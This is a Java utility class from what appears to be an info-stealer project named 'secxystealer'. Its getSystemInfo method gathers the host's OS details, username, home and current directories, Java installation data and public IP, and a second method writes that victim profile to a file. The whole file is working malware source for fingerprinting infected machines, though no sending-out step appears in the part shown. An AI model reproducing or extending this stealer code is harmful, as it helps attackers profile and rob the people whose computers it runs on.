package dev.secxy.secxystealer.utils;

import java.io.BufferedWriter;
import java.io.FileWriter;
import java.io.IOException;

import static dev.secxy.secxystealer.utils.IPManager.getIP;

public class SystemManager {

    public static String getSystemInfo() {
        String osName = System.getProperty("os.name");
        String osVersion = System.getProperty("os.version");
        String osArch = System.getProperty("os.arch");

        String userName = System.getProperty("user.name");
        String userHome = System.getProperty("user.home");
        String userDir = System.getProperty("user.dir");

        String javaHome = System.getProperty("java.home");
        String javaVer = System.getProperty("java.version");
        String javaVendor = System.getProperty("java.vendor");

        String ipAddress = getIP();

        return String.format(
                "{ ------- System Info ------- }\n\n" +

                        "[Operating System]\n" +
                        "  Name        : %s\n" +
                        "  Version     : %s\n" +
                        "  Architecture: %s\n\n" +

                        "[User Info]\n" +
                        "  Username    : %s\n" +
                        "  Home Dir    : %s\n" +
                        "  Current Dir : %s\n\n" +

                        "[Java Info]\n" +
                        "  Java Home   : %s\n" +
                        "  Java Version: %s\n" +
                        "  Java Vendor : %s\n\n" +

                        "[Network]\n" +
                        "  Public IP   : %s\n",
                osName, osVersion, osArch,
                userName, userHome, userDir,
                javaHome, javaVer, javaVendor,
                ipAddress
        );
    }

    public static void saveSystemInfoToFile(String path) {
        try (BufferedWriter writer = new BufferedWriter(new FileWriter(path))) {
            writer.write(getSystemInfo());
            System.out.println("[+] System info saved to : " + path);
        } catch (IOException e) {
            System.err.println("[-] Failed to save system info : " + e.getMessage());
        }
    }
}